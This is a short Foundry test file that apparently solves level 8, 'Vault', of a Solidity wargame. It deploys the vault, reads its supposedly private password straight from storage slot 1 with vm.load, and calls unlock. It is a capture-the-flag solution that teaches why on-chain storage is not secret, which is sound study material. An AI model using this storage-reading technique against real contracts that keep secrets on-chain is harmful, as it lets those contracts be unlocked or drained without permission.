//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level08_Vault.sol";

contract Level08Test is Test {
    Vault public vault;

    function setUp() public {
        console.logBytes32(bytes32("narcotechs"));
        vault = new Vault(bytes32("narcotechs"));
    }

    function test_Exploit() public {
        console.log(vault.locked());

        bytes32 password = vm.load(address(vault), bytes32(uint256(1)));

        console.logBytes32(password);

        vault.unlock(password);

        console.log(vault.locked());
        assertEq(vault.locked(), false, "test not passed");
    }
}
